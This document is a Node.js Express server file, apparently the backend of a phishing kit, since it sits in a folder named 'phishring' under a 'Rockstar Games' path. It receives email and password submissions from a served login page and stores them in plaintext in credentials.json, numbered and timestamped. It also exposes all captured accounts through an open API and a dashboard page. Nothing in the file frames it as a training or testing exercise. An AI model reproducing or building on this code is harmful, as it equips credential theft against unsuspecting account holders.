const express = require('express');
const fs = require('fs');
const path = require('path');
const cors = require('cors');

const app = express();
const PORT = 3000;
const JSON_FILE_PATH = 'c:\\Users\\manis\\OneDrive\\Documents\\Rockstar Games\\phishring\\credentials.json';

// Middleware
app.use(cors());
app.use(express.json());
app.use(express.static('.'));

// Initialize credentials file if it doesn't exist
if (!fs.existsSync(JSON_FILE_PATH)) {
    fs.writeFileSync(JSON_FILE_PATH, JSON.stringify({}, null, 2));
}

// Endpoint to save credentials
app.post('/save-credentials', (req, res) => {
    try {
        const { email, password } = req.body;
        
        if (!email || !password) {
            return res.status(400).json({ error: 'Email and password are required' });
        }

        // Read existing data
        let existingData = {};
        if (fs.existsSync(JSON_FILE_PATH)) {
            const fileContent = fs.readFileSync(JSON_FILE_PATH, 'utf8');
            if (fileContent.trim()) {
                existingData = JSON.parse(fileContent);
            }
        }

        // Find the next account number
        const accountNumbers = Object.keys(existingData)
            .filter(key => key.startsWith('Account'))
            .map(key => parseInt(key.replace('Account', '')))
            .filter(num => !isNaN(num));
        
        const nextAccountNumber = accountNumbers.length > 0 ? Math.max(...accountNumbers) + 1 : 1;
        const accountKey = `Account${nextAccountNumber}`;

        // Add new credentials
        existingData[accountKey] = {
            username: email,
            password: password,
            timestamp: new Date().toISOString()
        };

        // Save to file
        fs.writeFileSync(JSON_FILE_PATH, JSON.stringify(existingData, null, 2));

        console.log(`Credentials saved: ${accountKey}`);
        res.json({ 
            success: true, 
            message: 'Credentials saved successfully',
            accountKey: accountKey
        });

    } catch (error) {
        console.error('Error saving credentials:', error);
        res.status(500).json({ error: 'Failed to save credentials' });
    }
});

// API endpoint to get all accounts
app.get('/api/accounts', (req, res) => {
    try {
        if (!fs.existsSync(JSON_FILE_PATH)) {
            return res.json({});
        }
        
        const fileContent = fs.readFileSync(JSON_FILE_PATH, 'utf8');
        const data = fileContent.trim() ? JSON.parse(fileContent) : {};
        
        res.json(data);
    } catch (error) {
        console.error('Error reading credentials:', error);
        res.status(500).json({ error: 'Failed to read credentials' });
    }
});

// Serve the dashboard page
app.get('/dashboard', (req, res) => {
    res.sendFile(path.join(__dirname, 'dashboard.html'));
});

// Serve the main page
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

app.listen(PORT, () => {
    console.log(`Server running on http://localhost:${PORT}`);
    console.log(`Credentials will be saved to: ${JSON_FILE_PATH}`);
});